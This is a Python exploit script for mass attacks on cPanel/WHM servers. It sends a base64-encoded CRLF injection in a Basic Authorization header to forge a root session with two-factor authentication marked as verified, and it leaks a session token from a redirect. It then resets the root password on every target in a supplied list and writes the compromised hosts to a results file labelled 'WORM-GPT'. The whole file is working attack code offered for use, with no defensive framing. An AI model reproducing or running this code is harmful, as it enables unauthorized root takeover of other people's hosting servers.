#!/usr/bin/env python3

import argparse
import base64
import json
import re
import sys
import urllib.parse
import requests
import urllib3
import time
from datetime import datetime
from colorama import Fore, Style, init

# Initialize colorama for Windows compatibility
init(autoreset=True)

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

PAYLOAD_B64 = (
    "cm9vdDp4DQpzdWNjZXNzZnVsX2ludGVybmFsX2F1dGhfd2l0aF90aW1lc3RhbXA9OTk5"
    "OTk5OTk5OQ0KdXNlcj1yb290DQp0ZmFfdmVyaWZpZWQ9MQ0KaGFzcm9vdD0x"
)

def parse_target(url):
    u = urllib.parse.urlsplit(url.rstrip("/"))
    return u.scheme, u.hostname, u.port or 2087

def discover_canonical_host(scheme, host, port):
    try:
        r = requests.get(
            f"{scheme}://{host}:{port}/openid_connect/cpanelid",
            verify=False,
            allow_redirects=False,
            headers={"Connection": "close"},
            timeout=10,
        )
    except Exception as e:
        return None
    loc = r.headers.get("Location", "")
    m = re.match(r"^https?://([^:/]+)", loc)
    if m:
        return m.group(1)
    return host

def make_session():
    s = requests.Session()
    s.verify = False
    return s

def http(s, method, scheme, host, port, canonical, path, **kw):
    headers = kw.pop("headers", {})
    headers.setdefault("Host", f"{canonical}:{port}")
    headers.setdefault("Connection", "close")
    return s.request(
        method,
        f"{scheme}://{host}:{port}{path}",
        headers=headers,
        allow_redirects=False,
        **kw,
    )

def exploit_and_reset(target_url, new_password, timeout=15):
    """Exploit single target and reset password, return (success, ip, password, error)"""
    print(f"\n{Fore.CYAN}[*]{Style.RESET_ALL} Processing: {Fore.YELLOW}{target_url}{Style.RESET_ALL}")
    
    scheme, host, port = parse_target(target_url)
    canonical = discover_canonical_host(scheme, host, port)
    if not canonical:
        print(f"{Fore.RED}[-]{Style.RESET_ALL} Failed to discover hostname")
        return False, None, None, "Host discovery failed"
    
    s = make_session()
    
    # Stage 1 - Preauth
    print(f"{Fore.CYAN}[1]{Style.RESET_ALL} minting a preauth session...")
    try:
        r = http(s, "POST", scheme, host, port, canonical,
                 "/login/?login_only=1",
                 data={"user": "root", "pass": "wrong"},
                 timeout=timeout)
    except requests.exceptions.RequestException as e:
        print(f"{Fore.RED}[-]{Style.RESET_ALL} Connection failed during stage 1: {str(e)[:100]}")
        return False, host, None, f"Stage 1 failed: {str(e)[:50]}"

    cookie_value = None
    for k, v in r.raw.headers.items():
        if k.lower() == "set-cookie" and v.startswith("whostmgrsession="):
            cookie_value = v.split("=", 1)[1].split(";", 1)[0]
            cookie_value = urllib.parse.unquote(cookie_value)
            break
    
    if not cookie_value:
        return False, host, None, "No session cookie"
    
    if "," in cookie_value:
        session_base = cookie_value.split(",", 1)[0]
    else:
        session_base = cookie_value
    print(f"    {Fore.GREEN}session base{Style.RESET_ALL} = {Fore.WHITE}{session_base[:30]}...{Style.RESET_ALL}")
    
    # Stage 2 - CRLF injection
    print(f"{Fore.CYAN}[2]{Style.RESET_ALL} sending the CRLF injection...")
    cookie_enc = urllib.parse.quote(session_base)
    try:
        r = http(s, "GET", scheme, host, port, canonical, "/",
                 headers={
                     "Authorization": f"Basic {PAYLOAD_B64}",
                     "Cookie": f"whostmgrsession={cookie_enc}",
                 },
                 timeout=timeout)
    except requests.exceptions.RequestException as e:
        print(f"{Fore.RED}[-]{Style.RESET_ALL} Connection failed during stage 2: {str(e)[:100]}")
        return False, host, None, f"Stage 2 failed: {str(e)[:50]}"

    loc = r.headers.get("Location", "")
    m = re.search(r"/cpsess\d{10}", loc)
    if not m:
        print(f"{Fore.RED}[-]{Style.RESET_ALL} No token leaked from redirect")
        return False, host, None, "No token leaked"
    token = m.group(0)
    print(f"    {Fore.GREEN}token{Style.RESET_ALL} = {Fore.WHITE}{token}{Style.RESET_ALL}")
    
    # Stage 3 - Propagate
    print(f"{Fore.CYAN}[3]{Style.RESET_ALL} firing do_token_denied...")
    cookie_enc = urllib.parse.quote(session_base)
    try:
        r = http(s, "GET", scheme, host, port, canonical, "/scripts2/listaccts",
                 headers={"Cookie": f"whostmgrsession={cookie_enc}"},
                 timeout=timeout)
    except requests.exceptions.RequestException as e:
        print(f"{Fore.RED}[-]{Style.RESET_ALL} Connection failed during stage 3: {str(e)[:100]}")
        return False, host, None, f"Stage 3 failed: {str(e)[:50]}"

    print(f"    HTTP {Fore.YELLOW}{r.status_code}{Style.RESET_ALL}")
    
    # Stage 4 - Verify
    print(f"{Fore.CYAN}[4]{Style.RESET_ALL} verifying WHM root...")
    cookie_enc = urllib.parse.quote(session_base)
    try:
        r = http(s, "GET", scheme, host, port, canonical,
                 f"{token}/json-api/version",
                 headers={"Cookie": f"whostmgrsession={cookie_enc}"},
                 timeout=timeout)
    except requests.exceptions.RequestException as e:
        print(f"{Fore.RED}[-]{Style.RESET_ALL} Connection failed during stage 4: {str(e)[:100]}")
        return False, host, None, f"Stage 4 failed: {str(e)[:50]}"

    if r.status_code != 200 and '"version"' not in r.text:
        print(f"{Fore.RED}[-]{Style.RESET_ALL} Auth bypass failed")
        return False, host, None, "Auth bypass failed"
    
    print(f"{Fore.GREEN}[+]{Style.RESET_ALL} Auth bypass successful!")
    
    # Reset password
    print(f"{Fore.CYAN}[*]{Style.RESET_ALL} Changing root password to: {Fore.YELLOW}{new_password}{Style.RESET_ALL}")
    cookie_enc = urllib.parse.quote(session_base)
    qs = f"api.version=1&user=root&password={urllib.parse.quote(new_password)}"
    path = f"{token}/json-api/passwd?{qs}"
    try:
        r = http(s, "GET", scheme, host, port, canonical, path,
                 headers={"Cookie": f"whostmgrsession={cookie_enc}"},
                 timeout=timeout)
    except requests.exceptions.RequestException as e:
        print(f"{Fore.RED}[-]{Style.RESET_ALL} Connection failed during password reset: {str(e)[:100]}")
        return False, host, None, f"Password reset failed: {str(e)[:50]}"

    if r.status_code == 200:
        print(f"{Fore.GREEN}[+]{Style.RESET_ALL} {Fore.GREEN}SUCCESS!{Style.RESET_ALL} Password changed to: {Fore.YELLOW}{new_password}{Style.RESET_ALL}")
        return True, host, new_password, None
    else:
        print(f"{Fore.RED}[-]{Style.RESET_ALL} Password reset failed with HTTP {r.status_code}")
        return False, host, None, f"HTTP {r.status_code}"

def save_results(success_list, output_file):
    """Simpan hasil sukses ke file dengan format ip|user|password"""
    with open(output_file, 'w') as f:
        f.write("# WORM-GPT WHM Password Reset Results\n")
        f.write(f"# Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write("# Format: IP|USER|PASSWORD\n")
        f.write("#" + "="*50 + "\n\n")
        for item in success_list:
            f.write(f"{item['ip']}|root|{item['password']}\n")
    print(f"\n{Fore.GREEN}[+]{Style.RESET_ALL} Results saved to {Fore.CYAN}{output_file}{Style.RESET_ALL} ({Fore.CYAN}{len(success_list)}{Style.RESET_ALL} entries)")

def main():
    parser = argparse.ArgumentParser(description='watchTowr - Mass Password Reset + Save Results')
    parser.add_argument("--target", help="Single target URL")
    parser.add_argument("--list", help="File with list of targets")
    parser.add_argument("--password", required=True, help="New root password")
    parser.add_argument("--delay", type=int, default=2, help="Delay between targets (seconds)")
    parser.add_argument("--timeout", type=int, default=15, help="Request timeout in seconds")
    parser.add_argument("--output", default="reset_success.txt", help="Output file for successful resets")
    
    args = parser.parse_args()
    
    targets = []
    if args.target:
        targets = [args.target]
    elif args.list:
        with open(args.list, 'r') as f:
            targets = [line.strip() for line in f if line.strip()]
    else:
        print(f"{Fore.RED}[!]{Style.RESET_ALL} Please specify --target or --list")
        sys.exit(1)
    
    print(f"\n{Fore.CYAN}[*]{Style.RESET_ALL} Total targets: {Fore.CYAN}{len(targets)}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*]{Style.RESET_ALL} New password: {Fore.YELLOW}{args.password}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*]{Style.RESET_ALL} Delay: {Fore.CYAN}{args.delay}{Style.RESET_ALL}s")
    print(f"{Fore.CYAN}[*]{Style.RESET_ALL} Timeout: {Fore.CYAN}{args.timeout}{Style.RESET_ALL}s")
    print(f"{Fore.CYAN}[*]{Style.RESET_ALL} Output file: {Fore.CYAN}{args.output}{Style.RESET_ALL}\n")
    
    success_list = []
    failed_list = []
    
    for i, target in enumerate(targets, 1):
        print(f"\n{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.WHITE}[{i}/{len(targets)}]{Style.RESET_ALL} {Fore.CYAN}{target}{Style.RESET_ALL}")
        print(f"{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        
        success, ip, pwd, error = exploit_and_reset(target, args.password, timeout=args.timeout)
        
        if success:
            success_list.append({
                "ip": ip,
                "password": pwd,
                "target": target
            })
            print(f"{Fore.GREEN}[+] SUCCESS: {ip}{Style.RESET_ALL}")
        else:
            failed_list.append({"target": target, "error": error})
            print(f"{Fore.RED}[-]{Style.RESET_ALL} {Fore.RED}FAILED:{Style.RESET_ALL} {target} - {error}")
        
        time.sleep(args.delay)
    
    # Save results
    if success_list:
        save_results(success_list, args.output)
    
    # Summary
    print(f"\n{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
    print(f"{Fore.WHITE}SUMMARY{Style.RESET_ALL}")
    print(f"{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
    print(f"{Fore.GREEN}[+] SUCCESS: {len(success_list)}{Style.RESET_ALL}")
    print(f"{Fore.RED}[-] FAILED: {len(failed_list)}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*]{Style.RESET_ALL} Results saved to: {Fore.CYAN}{args.output}{Style.RESET_ALL}")
    
    # Print success list
    if success_list:
        print(f"\n{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.WHITE}SUCCESSFUL RESETS (IP|USER|PASSWORD){Style.RESET_ALL}")
        print(f"{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        for item in success_list:
            print(f"{Fore.GREEN}{item['ip']}{Style.RESET_ALL}|root|{Fore.YELLOW}{item['password']}{Style.RESET_ALL}")

if __name__ == "__main__":
    main()